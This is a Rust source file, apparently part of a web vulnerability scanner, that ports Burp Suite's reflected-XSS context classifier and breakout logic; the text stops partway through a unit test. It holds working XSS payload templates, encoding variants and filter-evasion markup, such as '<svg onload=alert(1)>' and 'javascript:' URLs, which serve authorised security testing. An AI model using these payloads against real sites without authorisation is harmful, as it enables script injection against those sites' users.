//! Burp's XSS reflection-context classifier, ported from burp.Zueq.
//!
//! Burp's XSS check (burp.Zi6p -> Zgkd -> Zguu) first decides *where* a
//! reflected marker landed, as one of 26 context ids (burp.Zgd7.ZP), and
//! then runs the breakout handler for that context (burp.Zglf.Zt). This
//! module ports the classification:
//!
//! * inside a tag: tag name -> 2, attribute name -> 3, attribute value by
//!   quote (`"` `'` `` ` `` unquoted) -> 4/5/6/7, shifted to 8..11 for URL
//!   attributes that can run `javascript:` (Zueq.ZZ: src/data on
//!   iframe/object/embed/frame, href on a/math, formaction on button/input,
//!   action on form) and to 12..15 for event-handler attributes (Zueq.ZK,
//!   151 names decoded at runtime);
//! * comment -> 23;
//! * text, by the innermost open raw element (Zueq.ZH): script -> the JS
//!   scanner Zueq.Zu (`"` string 16, `'` string 17, `//` comment 24,
//!   `/* */` comment 25, code 18), xmp 20, noscript 21, title 22, else 19.
//!
//! WebProbe adds three: text of a script's template literal 26, textarea 27
//! and style 28 (#1816). A tag in the last two is text until they are closed.

use std::collections::HashMap;

/// Event-handler attribute names (burp.Zueq.ZK, decoded at runtime).
const EVENT_HANDLERS: &str = include_str!("xss_event_handlers.txt");

fn is_event_handler(attr: &str) -> bool {
    EVENT_HANDLERS
        .lines()
        .any(|l| l.trim().eq_ignore_ascii_case(attr))
}

/// burp.Zueq.ZZ: attributes whose value is a navigable URL.
fn is_script_url_attr(tag: &str, attr: &str) -> bool {
    let (t, a) = (tag.to_ascii_lowercase(), attr.to_ascii_lowercase());
    ((a == "src" || a == "data") && matches!(t.as_str(), "iframe" | "object" | "embed" | "frame"))
        || (a == "href" && matches!(t.as_str(), "a" | "math"))
        || (a == "formaction" && matches!(t.as_str(), "button" | "input"))
        || (a == "action" && t == "form")
}

/// burp.Zueq.Zu: the JS lexical state at `pos` of a script body.
fn js_context(script: &str, pos: usize) -> u8 {
    let b = script.as_bytes();
    // 0 = in "..", 1 = in '..', 2 = code, 3 = // comment, 4 = /* comment,
    // 5 = in a template literal
    let mut state = 2u8;
    // The braces open in each `${` the code is inside of.
    let mut holes: Vec<usize> = Vec::new();
    let mut i = 0;
    while i < pos.min(b.len()) {
        let c = b[i];
        match state {
            2 => match c {
                b'"' => state = 0,
                b'\'' => state = 1,
                b'`' => state = 5,
                b'{' => {
                    if let Some(open) = holes.last_mut() {
                        *open += 1;
                    }
                }
                b'}' => match holes.last_mut() {
                    Some(0) => {
                        holes.pop();
                        state = 5;
                    }
                    Some(open) => *open -= 1,
                    None => {}
                },
                b'/' if b.get(i + 1) == Some(&b'/') => {
                    state = 3;
                    i += 1;
                }
                b'/' if b.get(i + 1) == Some(&b'*') => {
                    state = 4;
                    i += 1;
                }
                _ => {}
            },
            0 | 1 => {
                if c == b'\\' {
                    i += 1;
                } else if (state == 0 && c == b'"') || (state == 1 && c == b'\'') {
                    state = 2;
                }
            }
            3 => {
                if c == b'\n' {
                    state = 2;
                }
            }
            5 => match c {
                b'\\' => i += 1,
                b'`' => state = 2,
                b'$' if b.get(i + 1) == Some(&b'{') => {
                    holes.push(0);
                    state = 2;
                    i += 1;
                }
                _ => {}
            },
            _ => {
                if c == b'*' && b.get(i + 1) == Some(&b'/') {
                    state = 2;
                    i += 1;
                }
            }
        }
        i += 1;
    }
    match state {
        0 => 16,
        1 => 17,
        3 => 24,
        4 => 25,
        5 => 26,
        _ => 18,
    }
}

/// Where the tag that begins at `from` ends: at its first `>` that is in no
/// quoted attribute value (`onclick="if(n>0)go()"`). A quote that nothing
/// closes counts for nothing.
fn tag_end(body: &str, from: usize) -> usize {
    let b = body.as_bytes();
    let first = || body[from..].find('>').map_or(b.len(), |x| x + from);
    if !b.get(from + 1).is_some_and(u8::is_ascii_alphabetic) {
        return first();
    }
    let mut i = from + 1;
    // Whether the last character that is no blank was a `=`.
    let mut value = false;
    while i < b.len() {
        match b[i] {
            b'>' => return i,
            quote @ (b'"' | b'\'') if value => {
                let Some(end) = body[i + 1..].find(quote as char) else {
                    return first();
                };
                i += 1 + end;
                value = false;
            }
            c if c.is_ascii_whitespace() => {}
            c => value = c == b'=',
        }
        i += 1;
    }
    b.len()
}

/// The context id (burp.Zgd7.ZP) of the reflection at byte offset `pos`.
pub fn classify(body: &str, pos: usize) -> u8 {
    let b = body.as_bytes();
    let mut open: Vec<String> = Vec::new();
    // How many of each tag are open, so that an end tag nothing opened does
    // not search the whole stack.
    let mut opened: HashMap<String, usize> = HashMap::new();
    let mut i = 0;
    while i < b.len() {
        if b[i] != b'<' {
            // text run up to the next '<'
            let end = body[i..].find('<').map(|x| x + i).unwrap_or(b.len());
            if pos >= i && pos < end {
                return text_context(&open, body, i, pos);
            }
            i = end;
            continue;
        }
        if body[i..].starts_with("<!--") {
            let end = body[i + 4..]
                .find("-->")
                .map(|x| x + i + 7)
                .unwrap_or(b.len());
            if pos >= i && pos < end {
                return 23;
            }
            i = end;
            continue;
        }
        let gt = tag_end(body, i);
        let inner = &body[i + 1..gt.min(b.len())];
        let closing = inner.starts_with('/');
        let name_start = i + 1 + usize::from(closing);
        let name_len = body[name_start..gt]
            .find(|c: char| c.is_ascii_whitespace() || c == '/' || c == '>')
            .unwrap_or(gt - name_start);
        let tag = body[name_start..name_start + name_len].to_ascii_lowercase();
        if pos >= i && pos <= gt {
            if pos < name_start + name_len.max(1) {
                return 2;
            }
            return attr_context(body, &tag, name_start + name_len, gt, pos);
        }
        if closing {
            if opened.get(&tag).is_some_and(|n| *n > 0) {
                while let Some(t) = open.pop() {
                    if let Some(n) = opened.get_mut(&t) {
                        *n -= 1;
                    }
                    if t == tag {
                        break;
                    }
                }
            }
        } else if !inner.trim_end().ends_with('/') && !tag.is_empty() {
            open.push(tag.clone());
            *opened.entry(tag.clone()).or_default() += 1;
            if tag == "script"
                || tag == "xmp"
                || tag == "title"
                || tag == "noscript"
                || tag == "style"
                || tag == "textarea"
            {
                // raw text up to the matching close tag
                let close = format!("</{tag}");
                let start = gt + 1;
                let end = webprobe_support::util::find_ci(&body[start..], &close)
                    .map_or(b.len(), |x| x + start);
                if pos >= start && pos < end {
                    return text_context(&open, body, start, pos);
                }
                i = end;
                continue;
            }
        }
        i = gt + 1;
    }
    19
}

fn text_context(open: &[String], body: &str, start: usize, pos: usize) -> u8 {
    let has = |t: &str| open.iter().any(|o| o == t);
    if has("script") {
        js_context(&body[start..], pos - start)
    } else if has("xmp") {
        20
    } else if has("noscript") {
        21
    } else if has("title") {
        22
    } else if has("textarea") {
        27
    } else if has("style") {
        28
    } else {
        19
    }
}

fn attr_context(body: &str, tag: &str, from: usize, gt: usize, pos: usize) -> u8 {
    let b = body.as_bytes();
    let mut i = from;
    while i < gt {
        while i < gt && (b[i].is_ascii_whitespace() || b[i] == b'/') {
            i += 1;
        }
        let ns = i;
        while i < gt && !b[i].is_ascii_whitespace() && b[i] != b'=' && b[i] != b'/' {
            i += 1;
        }
        let name = &body[ns..i];
        if pos >= ns && pos < i.max(ns + 1) {
            return 3;
        }
        while i < gt && b[i].is_ascii_whitespace() {
            i += 1;
        }
        if i < gt && b[i] == b'=' {
            i += 1;
            while i < gt && b[i].is_ascii_whitespace() {
                i += 1;
            }
            let (quote, vs) = match b.get(i) {
                Some(b'"') => (0u8, i + 1),
                Some(b'\'') => (1, i + 1),
                Some(b'`') => (2, i + 1),
                _ => (3, i),
            };
            let ve = if quote < 3 {
                let q = b[i];
                body[vs..gt].find(q as char).map(|x| x + vs).unwrap_or(gt)
            } else {
                body[vs..gt]
                    .find(|c: char| c.is_ascii_whitespace())
                    .map(|x| x + vs)
                    .unwrap_or(gt)
            };
            if pos >= vs && pos <= ve {
                let base = if is_script_url_attr(tag, name) {
                    8
                } else if is_event_handler(name) {
                    12
                } else {
                    4
                };
                return base + quote;
            }
            i = ve + usize::from(quote < 3);
        }
        if i == ns {
            i += 1;
        }
    }
    3
}

// ================= XSS breakout payloads (burp.Zglf handler trees) =================

/// Scripts that prove a flaw. The first is the one that is tried everywhere;
/// the others are for filters that know it by its name or its brackets.
pub const XSS_POCS: [&str; 5] = [
    "alert(1)",
    "confirm(1)",
    "prompt(1)",
    "alert`1`",
    "document.title=1",
];

/// A breakout template for one context, ported from the burp.Zuw7 leaf for
/// that context. `{P}` = PoC, `{M}`/`{M2}` = random markers. `signature` is a
/// substring whose unencoded survival proves the context was broken.
pub struct XssTemplate {
    pub template: &'static str,
    pub signature: &'static str,
}

const fn xt(template: &'static str, signature: &'static str) -> XssTemplate {
    XssTemplate {
        template,
        signature,
    }
}

/// Burp's breakout templates per context id (burp.Zgd7.ZP), in handler-tree
/// order (burp.Zw2t text breakout; burp.Zuce attribute breakout).
pub fn xss_templates(context: u8) -> Vec<XssTemplate> {
    let text = || {
        vec![
            xt("{M}<script>{P}</script>{M2}", "<script>"),
            xt("{M}<ScRiPt>{P}</ScRiPt>{M2}", "<ScRiPt>"),
            xt("{M}<img src=a onerror={P}>{M2}", "onerror="),
        ]
    };
    match context {
        19 | 0 | 2 | 3 => text(),
        4 => vec![
            xt("{M}\"><script>{P}</script>{M2}", "\"><script>"),
            xt("{M}\"><img src=a onerror={P}>{M2}", "\"><img"),
            xt("{M}\" a=b{M2}", "\" a=b"),
        ],
        5 => vec![
            xt("{M}'><script>{P}</script>{M2}", "'><script>"),
            xt("{M}'><img src=a onerror={P}>{M2}", "'><img"),
            xt("{M}' a=b{M2}", "' a=b"),
        ],
        6 => vec![
            xt("{M}`><script>{P}</script>{M2}", "`><script>"),
            xt("{M}`><img src=a onerror={P}>{M2}", "`><img"),
            xt("{M}` a=b{M2}", "` a=b"),
        ],
        // burp.Zszd for an unquoted value: break out of the tag (Zw2t ">"),
        // else add an attribute (Zc1c: " a=b" first, then, through Zpzu(32),
        // an event handler after a space). Build 52685 sent
        // `x onload=alert(1) y` for an `<img src=VALUE ...>`; which handler
        // name Burp picks for other tags was not traced.
        7 => vec![
            xt("{M}><script>{P}</script>{M2}", "><script>"),
            xt("{M} onload={P} {M2}", " onload="),
        ],
        // A URL is an attribute value too, and `javascript:` helps only where
        // it begins.
        8..=11 => {
            let mut all = vec![xt("javascript:{P}//{M}", "javascript:")];
            all.extend(xss_templates(context - 4));
            all
        }
        12 => vec![xt("{M}\" onclick={P} x=\"{M2}", "\" onclick=")],
        13 => vec![xt("{M}' onclick={P} x='{M2}", "' onclick=")],
        14 => vec![xt("{M}` onclick={P} x=`{M2}", "` onclick=")],
        15 => vec![xt("{M} onclick={P} {M2}", " onclick=")],
        16 => vec![xt("{M}\";{P}//{M2}", "\";"), xt("{M}\"-{P}-\"{M2}", "\"-")],
        17 => vec![xt("{M}';{P}//{M2}", "';"), xt("{M}'-{P}-'{M2}", "'-")],
        18 => vec![xt("{M};{P}//{M2}", ";")],
        20 => vec![xt("{M}</xmp><script>{P}</script>{M2}", "</xmp>")],
        21 => vec![xt("{M}</noscript><script>{P}</script>{M2}", "</noscript>")],
        22 => vec![xt("{M}</title><script>{P}</script>{M2}", "</title>")],
        23 => vec![xt("{M}--><script>{P}</script>{M2}", "-->")],
        24 => vec![xt("{M}\n{P}//{M2}", "\n")],
        25 => vec![xt("{M}*/{P}/*{M2}", "*/")],
        26 => vec![xt("{M}${{P}}{M2}", "${"), xt("{M}`-{P}-`{M2}", "`-")],
        27 => vec![xt("{M}</textarea><script>{P}</script>{M2}", "</textarea>")],
        28 => vec![xt("{M}</style><script>{P}</script>{M2}", "</style>")],
        _ => vec![],
    }
}

pub struct XssHit {
    pub payload: String,
    pub context: u8,
    /// The markup came back in another letter case (`<SCRIPT>`). It is markup
    /// all the same: names in HTML have no case.
    pub other_case: bool,
    /// The payload ends a string of the script an attribute holds
    /// ([`attribute_script`]); its quotes can have come back as entities.
    pub in_attribute_script: bool,
}

/// burp.Zcyd chain: a payload is tried raw, then %xx (Zw9s mode 1), then
/// NUL-prefixed (mode 2).
/// burp.Zw9s.Zi: letters and digits kept, every other char as %xx.
fn zw9s_encode(s: &str) -> String {
    s.chars()
        .map(|c| {
            if c.is_alphanumeric() {
                c.to_string()
            } else {
                format!("%{:02x}", (c as u32) & 0xff)
            }
        })
        .collect()
}

/// The %xx form as it must leave this crate. Burp encodes the payload for
/// the insertion point after Zw9s, so its `%` goes out as `%25` and a
/// server that URL-decodes twice gets the payload back (on the wire:
/// `%253cscript%253e`, seen from build 52685). WebProbe's query and body
/// encoder (`encode_query_payload`) passes `%` through, so that second
/// encoding is applied here; without it the %xx form is only a second
/// spelling of the raw payload.
fn zw9s_for_wire(payload: &str) -> String {
    zw9s_encode(payload).replace('%', "%25")
}

/// The %xx form goes out both ways. Where the transport does not URL-decode
/// (a JSON value, a cookie, a header, a path segment) `%xx` as it is is
/// what Burp's insertion point sends. In a query string or a form body
/// Burp's is `%25xx`; there the plain `%xx` repeats the raw payload and
/// costs one request.
fn xss_variants(payload: &str) -> Vec<String> {
    vec![
        payload.to_string(),
        zw9s_encode(payload),
        zw9s_for_wire(payload),
        format!("\0{payload}"),
    ]
}

/// Whether a browser would parse this response as markup, so that markup
/// echoed in it can run. A response declared as JSON, script or a style
/// sheet is used as that: a `<script>` inside a JSON string is data. No
/// declared type leaves the browser to sniff, so it counts as markup.
///
/// `text/plain` counts as markup too. Burp reports there: build 52685
/// raised reflected and stored XSS, confidence certain, on three
/// `text/plain` answers of a labelled target (an HTML fragment that a page
/// script inserts), and such a fragment is exactly where the type says
/// nothing about how the text is used. Whether Burp also reports on the
/// types still excluded here was not measured.
pub fn renders_as_markup(response: &[u8]) -> bool {
    let parts = webprobe_support::util::parse_http(response);
    // The body of a redirect is not shown: the browser follows it, or stops
    // with an error of its own at an address it does not open.
    let redirects = parts.status.starts_with('3')
        && webprobe_support::util::get_header(&parts.headers, "Location")
            .is_some_and(|to| !to.trim().is_empty());
    if redirects {
        return false;
    }
    let Some(declared) = webprobe_support::util::get_header(&parts.headers, "Content-Type") else {
        return true;
    };
    let kind = declared
        .split(';')
        .next()
        .unwrap_or("")
        .trim()
        .to_ascii_lowercase();
    !(kind == "application/json"
        || kind.ends_with("+json")
        || kind == "text/css"
        || kind == "text/javascript"
        || kind == "application/javascript"
        || kind == "application/x-javascript")
}

/// What a URL that is a script begins with.
const SCRIPT_URL: &str = "javascript:";

/// Whether `javascript:` at `at` can run in a URL attribute of this context:
/// only where the URL begins. A browser skips the blanks and control
/// characters before it.
fn begins_url(body: &str, at: usize, context: u8) -> bool {
    let opened_by = match context {
        8 => '"',
        9 => '\'',
        10 => '`',
        11 => '=',
        _ => return true,
    };
    body[..at]
        .trim_end_matches(|c: char| c <= ' ')
        .ends_with(opened_by)
}

/// How much of an attribute's script is read, before a value and after it.
const MAX_ATTRIBUTE: usize = 16 << 10;

/// The script a quoted attribute holds, an event handler or a URL that begins
/// `javascript:`: what stands before `at` in it, and what follows, up to
/// [`MAX_ATTRIBUTE`]. Both as the script engine gets them: the browser has
/// decoded the entities of the attribute by then, and the %xx of the URL. A
/// backtick is no quote to a browser.
fn attribute_script(body: &str, at: usize, context: u8) -> Option<(String, String)> {
    let quote = match context {
        8 | 12 => '"',
        9 | 13 => '\'',
        _ => return None,
    };
    let from = body[..at].rfind(quote)? + 1;
    if at - from > MAX_ATTRIBUTE {
        return None;
    }
    let mut to = body.len().min(at + MAX_ATTRIBUTE);
    while !body.is_char_boundary(to) {
        to -= 1;
    }
    to = body[at..to].find(quote).map_or(to, |n| at + n);
    let decode = webprobe_support::util::html_decode;
    let (before, after) = (decode(&body[from..at]), decode(&body[at..to]));
    if context >= 12 {
        return Some((before, after));
    }
    let url = before.trim_start_matches(|c: char| c <= ' ');
    let scheme = url.get(..SCRIPT_URL.len())?;
    (scheme.eq_ignore_ascii_case(SCRIPT_URL)).then(|| {
        (
            percent_decode(&url[SCRIPT_URL.len()..]),
            percent_decode(&after),
        )
    })
}

fn percent_decode(text: &str) -> String {
    let b = text.as_bytes();
    let hex = |i: usize| b.get(i).and_then(|c| (*c as char).to_digit(16));
    let mut out = Vec::with_capacity(b.len());
    let mut i = 0;
    while i < b.len() {
        match (b[i], hex(i + 1), hex(i + 2)) {
            (b'%', Some(high), Some(low)) => {
                out.push((high * 16 + low) as u8);
                i += 3;
            }
            (c, ..) => {
                out.push(c);
                i += 1;
            }
        }
    }
    String::from_utf8_lossy(&out).into_owned()
}

/// The quote that ends the string `script` stops in, if it does in one. A
/// quote in a regular expression is taken for one that opens a string.
fn open_string(script: &str) -> Option<char> {
    match js_context(script, script.len()) {
        16 => Some('"'),
        17 => Some('\''),
        26 => Some('`'),
        _ => None,
    }
}

/// How many places of one value are looked at whatever the page's size.
const MIN_PLACES: usize = 64;
/// How much of a page is read again for the places after those: each place
/// is classified from the start of the page.
const MAX_REREAD: usize = 64 << 20;

/// Where `text` is in `body`, in page order.
fn places<'a>(body: &'a str, text: &'a str) -> impl Iterator<Item = usize> + 'a {
    let mut read = 0;
    body.match_indices(text)
        .map(|(at, _)| at)
        .enumerate()
        .take_while(move |(n, at)| {
            read += *at;
            *n < MIN_PLACES || read <= MAX_REREAD
        })
        .map(|(_, at)| at)
}

/// Where a value is reflected, in page order, and in which context.
fn reflections(body: &str, marker: &str) -> Vec<(usize, u8)> {
    places(body, marker)
        .map(|at| (at, classify(body, at)))
        .collect()
}

/// burp.Zi6p reflected XSS: classify where a marker reflects, then try those
/// contexts' breakout templates. A template succeeds when the whole expanded
/// payload survives unencoded in the response body (an approximation of
/// Burp's HTML re-parse, burp.Zi_x/Zw8c). Appended first, then replaced
/// (burp.Zguu APPEND then REPLACE).
///
/// A page often shows a value more than once, encoded in its title and as it
/// is in a script, so every place is tried (#1816). A payload for one place
/// proves nothing in another (`";alert(1)//` is harmless as text): with
/// several, it has to come back in a place it was made for.
pub fn run_xss_check<F: FnMut(&str) -> Option<Vec<u8>>>(value: &str, send: F) -> Option<XssHit> {
    run_xss_check_again(value, Again::default(), send)
}

/// How often a probe is sent again when the answer shows nothing of it. A
/// request that saves a value and then prints what is saved can print the
/// value of another request that was answered at the same time.
#[derive(Clone, Copy, Default)]
pub struct Again {
    /// Each time a marker is looked for.
    pub marker: usize,
    /// For all the payloads together, once the marker was seen.
    pub payloads: usize,
}

/// A payload is not sent more often than this in a row.
const MAX_IN_A_ROW: usize = 3;

/// [`run_xss_check`], with lost probes sent again.
pub fn run_xss_check_again<F: FnMut(&str) -> Option<Vec<u8>>>(
    value: &str,
    mut again: Again,
    mut send: F,
) -> Option<XssHit> {
    for append in [true, false] {
        let marker = rnd();
        let probe = if append {
            format!("{value}{marker}")
        } else {
            marker.clone()
        };
        let Some(resp) = send(&probe) else { continue };
        let mut body = body_of(&resp);
        for _ in 0..again.marker {
            if body.to_ascii_lowercase().contains(&marker) {
                break;
            }
            let Some(resp) = send(&probe) else { break };
            body = body_of(&resp);
        }
        let mut reflected = reflections(&body, &marker);
        let other_case = reflected.is_empty();
        if other_case {
            // Shown in upper case, say: read without regard to case.
            reflected = reflections(&body.to_ascii_lowercase(), &marker);
        }
        let mut contexts: Vec<u8> = Vec::new();
        for (_, context) in &reflected {
            if !contexts.contains(context) {
                contexts.push(*context);
            }
        }
        // Contexts that share a template share its requests.
        let mut attempts: Vec<(&'static str, Vec<u8>)> = Vec::new();
        for &context in &contexts {
            for t in xss_templates(context) {
                // Script has a case, markup has none.
                if other_case && !t.template.contains('<') {
                    continue;
                }
                if t.template.starts_with(SCRIPT_URL)
                    && !(reflected.iter())
                        .any(|(at, c)| *c == context && begins_url(&body, *at, *c))
                {
                    continue;
                }
                match attempts.iter_mut().find(|(sent, _)| *sent == t.template) {
                    Some((_, made_for)) => made_for.push(context),
                    None => attempts.push((t.template, vec![context])),
                }
            }
        }
        let mut probe = Probe {
            value: if append { value } else { "" },
            other_case,
            again: &mut again,
            send: &mut send,
        };
        for (template, made_for) in &attempts {
            let expanded = fill(template, XSS_POCS[0]);
            for variant in xss_variants(&expanded) {
                if let Some(hit) = probe.comes_back(&variant, &expanded, made_for) {
                    return Some(hit);
                }
            }
        }
        if !other_case {
            let mut strings: Vec<char> = (reflected.iter())
                .filter_map(|(at, context)| open_string(&attribute_script(&body, *at, *context)?.0))
                .collect();
            strings.sort_unstable();
            strings.dedup();
            for quote in strings {
                if let Some(hit) = probe.ends_the_string(quote) {
                    return Some(hit);
                }
            }
            if let Some(hit) = past_a_filter(&mut probe, &attempts) {
                return Some(hit);
            }
        }
    }
    None
}

/// Eight random letters.
fn rnd() -> String {
    use rand::Rng;
    let mut g = rand::thread_rng();
    (0..8)
        .map(|_| (b'a' + g.gen_range(0..26)) as char)
        .collect()
}

/// A template with its random words and its script put in.
fn fill(template: &str, script: &str) -> String {
    template
        .replace("{P}", script)
        .replace("{T}", &rnd())
        .replace("{M2}", &rnd())
        .replace("{M}", &rnd())
}

fn body_of(response: &[u8]) -> String {
    let p = webprobe_support::util::parse_http(response);
    String::from_utf8_lossy(&response[p.head_len.min(response.len())..]).into_owned()
}

/// One way of sending at one input whose reflections are known.
struct Probe<'a, F> {
    /// Sent before each payload.
    value: &'a str,
    other_case: bool,
    again: &'a mut Again,
    send: &'a mut F,
}

impl<F: FnMut(&str) -> Option<Vec<u8>>> Probe<'_, F> {
    /// Sends `v`, which holds `expected` in some spelling, and gives the body
    /// of the answer if a browser shows it.
    fn answer(&mut self, v: &str, expected: &str) -> Option<String> {
        let mut r = (self.send)(v)?;
        // The letters of the payload pass every filter that let the marker
        // through: without them this is another's answer, or the payload was
        // refused.
        let word = &expected[expected.len().saturating_sub(8)..];
        for _ in 0..self.again.payloads.min(MAX_IN_A_ROW) {
            if body_of(&r).to_ascii_lowercase().contains(word) {
                break;
            }
            self.again.payloads -= 1;
            let Some(next) = (self.send)(v) else { break };
            r = next;
        }
        renders_as_markup(&r).then(|| body_of(&r))
    }

    /// Sends what ends a string of an attribute's script with `quote`; a hit
    /// when the script the browser would run has it so.
    fn ends_the_string(&mut self, quote: char) -> Option<XssHit> {
        let expected = fill(&format!("{{M}}{quote}-{{P}}-{quote}{{M2}}"), XSS_POCS[0]);
        let v = format!("{}{expected}", self.value);
        let body = self.answer(&v, &expected)?;
        let word = expected.split(quote).next()?;
        let (_, context) = reflections(&body, word).into_iter().find(|(at, context)| {
            attribute_script(&body, *at, *context).is_some_and(|(before, after)| {
                open_string(&before) == Some(quote) && after.starts_with(&expected)
            })
        })?;
        Some(XssHit {
            payload: v,
            context,
            other_case: false,
            in_attribute_script: true,
        })
    }

    /// Sends `payload`; a hit when `expected`, which ends with a random word,
    /// comes back in a place of `made_for`. Markup runs as text as well, which
    /// is where an error page may show it.
    fn comes_back(&mut self, payload: &str, expected: &str, made_for: &[u8]) -> Option<XssHit> {
        let v = format!("{}{payload}", self.value);
        let mut body = self.answer(&v, expected)?;
        // Elsewhere in a URL it is a part of the address.
        let is_url = expected.starts_with(SCRIPT_URL);
        let is_markup = expected.contains('<');
        let mut expected = expected.to_string();
        if self.other_case {
            body.make_ascii_lowercase();
            expected.make_ascii_lowercase();
        }
        let (_, context) = places(&body, &expected)
            .map(|at| (at, classify(&body, at)))
            .find(|(at, context)| {
                (made_for.contains(context) || (is_markup && *context == 19))
                    && (!is_url || begins_url(&body, *at, *context))
            })?;
        Some(XssHit {
            payload: v,
            context,
            other_case: self.other_case,
            in_attribute_script: false,
        })
    }
}

/// Markup that runs a script, for filters that know `<script>` and `<img>`.
/// `{T}` is a made-up name, which is on no list. Each runs without a click.
const OTHER_MARKUP: [&str; 6] = [
    "<{T} onfocus={P} autofocus tabindex=1>",
    "<svg onload={P}>",
    "<details open ontoggle={P}>",
    "<input onfocus={P} autofocus>",
    "<iframe src=javascript:{P}>",
    "<script>{P}</script>",
];

/// The usual payloads did not come back. An application that encodes its
/// output is done with after one request for each kind of place: a made-up
/// tag, or a plain word where the script was. When that comes back as it was
/// sent, a filter took the usual payload out, and others are tried.
fn past_a_filter<F: FnMut(&str) -> Option<Vec<u8>>>(
    probe: &mut Probe<'_, F>,
    attempts: &[(&'static str, Vec<u8>)],
) -> Option<XssHit> {
    let mut try_one = |template: &str, script: &str, made_for: &[u8]| {
        let expanded = fill(template, script);
        probe.comes_back(&expanded, &expanded, made_for)
    };
    for (template, made_for) in attempts {
        // What closes the place the value is in: nothing in text, `">` in an
        // attribute.
        let markup = template
            .strip_prefix("{M}")
            .and_then(|t| t.strip_suffix("<script>{P}</script>{M2}"));
        if let Some(close) = markup {
            if try_one(&format!("{{M}}{close}<{{T}} a=b>{{M2}}"), "", made_for).is_none() {
                continue;
            }
            let shape = |markup: &str| format!("{{M}}{close}{markup}{{M2}}");
            // The first is the likeliest to pass: it looks for the script.
            for script in XSS_POCS {
                if let Some(hit) = try_one(&shape(OTHER_MARKUP[0]), script, made_for) {
                    return Some(hit);
                }
            }
            // Its handler is refused, then: a script that passes on its own,
            // in the other markup.
            let passes = XSS_POCS
                .iter()
                .find(|script| try_one("{M}{P}{M2}", script, made_for).is_some());
            if let Some(script) = passes {
                for markup in &OTHER_MARKUP[1..] {
                    if let Some(hit) = try_one(&shape(markup), script, made_for) {
                        return Some(hit);
                    }
                }
            }
        } else if template.contains("{P}") && !template.contains('<') {
            let word = rnd();
            if try_one(template, &word, made_for).is_none() {
                continue;
            }
            for script in &XSS_POCS[1..] {
                if let Some(hit) = try_one(template, script, made_for) {
                    return Some(hit);
                }
            }
        }
    }
    None
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn a_long_page_is_classified_in_one_pass() {
        let started = std::time::Instant::now();
        for page in [
            "<style>a</style>".repeat(200_000),
            format!("{}{}", "<a>".repeat(300_000), "</b>".repeat(300_000)),
        ] {
            let body = format!("{page}zz");
            assert_eq!(classify(&body, page.len()), 19);
        }
        assert!(started.elapsed() < std::time::Duration::from_secs(60));
        // An end tag closes what was opened inside it.
        let at = |html: &str| classify(html, html.find("zz").unwrap());
        assert_eq!(at("<noscript><b></noscript>zz</b>"), 19);
        assert_eq!(at("<xmp><b></xmp></b><xmp>zz"), 20);
    }

    #[test]
    fn xss_templates_cover_the_main_contexts() {
        // every context the classifier can emit has at least one template,
        // except the pure code context 18 which already executes.
        for c in [
            19u8, 4, 5, 6, 7, 8, 12, 16, 17, 20, 22, 23, 24, 25, 26, 27, 28,
        ] {
            assert!(!xss_templates(c).is_empty(), "context {c} has no template");
        }
        // text breakout uses Burp's real <script>/<ScRiPt>/onerror payloads.
        let t: Vec<&str> = xss_templates(19).iter().map(|x| x.signature).collect();
        assert_eq!(t, vec!["<script>", "<ScRiPt>", "onerror="]);
    }

    /// Filters that take out what they know: the flaw behind each is found.
    #[test]
    fn a_filter_that_knows_the_usual_payloads_is_passed() {
        let page = |shown: &str| {
            Some(format!("HTTP/1.1 200 OK\r\n\r\n<html><body>{shown}</body></html>").into_bytes())
        };
        let without = |v: &str, words: &[&str]| {
            let mut v = v.to_string();
            for word in words {
                while let Some(at) = v.to_ascii_lowercase().find(word) {
                    v.replace_range(at..at + word.len(), "");
                }
            }
            v
        };
        let found = |words: &[&str], html: &dyn Fn(&str) -> String| {
            run_xss_check("name", |v| page(&html(&without(v, words)))).map(|h| h.payload)
        };
        let text = |v: &str| format!("<p>{v}</p>");
        let hit = found(&["alert"], &text).expect("another script");
        assert!(hit.contains("confirm(1)"), "{hit}");
        let hit = found(&["(", ")"], &text).expect("a script without brackets");
        assert!(hit.contains("alert`1`"), "{hit}");
        let hit = found(&["<script", "<img", "<svg", "<input"], &text).expect("a made-up tag");
        assert!(hit.contains(" onfocus=alert(1) autofocus"), "{hit}");
        let hit = found(&["<script", "<img", "onfocus"], &text).expect("another handler");
        assert!(hit.contains("<svg onload=alert(1)>"), "{hit}");
        let hit = found(&["<script", "on"], &text).expect("a link that is a script");
        // The filter also takes "on" out of the random words, now and then: the
        // same tag with another script is as good (#2374).
        assert!(hit.contains("<iframe src=javascript:"), "{hit}");
        // In an attribute whose quote is taken out only before `a=`.
        let attribute = |v: &str| format!("<input value=\"{v}\">");
        let hit = found(&["\" a=", "alert", "<script"], &attribute).expect("an attribute");
        assert!(hit.contains("\"><") && hit.contains("confirm(1)"), "{hit}");
        let string = |v: &str| {
            let v = v.replace('<', "\\u003c");
            format!("<script>var a = \"{v}\";</script>")
        };
        let hit = found(&["alert"], &string).expect("a script string");
        assert!(hit.contains("\";confirm(1)//"), "{hit}");
    }

    /// Output that is encoded costs one request more in each of the two ways
    /// of sending, and is no finding; nor is a tag no script gets into.
    #[test]
    fn an_encoded_value_costs_one_request_more() {
        let sent = std::cell::Cell::new(0);
        let page = |shown: String| {
            sent.set(sent.get() + 1);
            Some(format!("HTTP/1.1 200 OK\r\n\r\n<html><body>{shown}</body></html>").into_bytes())
        };
        let encoded = |v: &str| page(v.replace('<', "&lt;"));
        assert!(run_xss_check("name", encoded).is_none());
        assert_eq!(sent.get(), 2 * (1 + 3 * 4 + 1));
        let tags_only = |v: &str| {
            page(if v.contains('=') && !v.contains("a=b") {
                String::new()
            } else {
                v.replace("script", "").replace("ScRiPt", "")
            })
        };
        sent.set(0);
        assert!(run_xss_check("name", tags_only).is_none());
        assert!(sent.get() <= 2 * (14 + 5 + 5 + 5), "{}", sent.get());
    }

    /// A form that saves the value and prints what is saved: three answers of
    /// four show what another request saved in between.
    #[test]
    fn a_probe_that_another_request_overwrote_is_sent_again() {
        let page = |v: &str| {
            Some(
                format!("HTTP/1.1 200 OK\r\n\r\n<html><body><p>{v}</p></body></html>").into_bytes(),
            )
        };
        let run = |again: Again, keep: &dyn Fn(&str) -> String| {
            let mut sent = 0;
            let hit = run_xss_check_again("2026-01-01", again, |v| {
                sent += 1;
                page(&if sent % 4 == 0 {
                    keep(v)
                } else {
                    "2026-01-01".into()
                })
            });
            (hit.is_some(), sent)
        };
        let again = Again {
            marker: 3,
            payloads: 12,
        };
        let as_is = |v: &str| v.to_string();
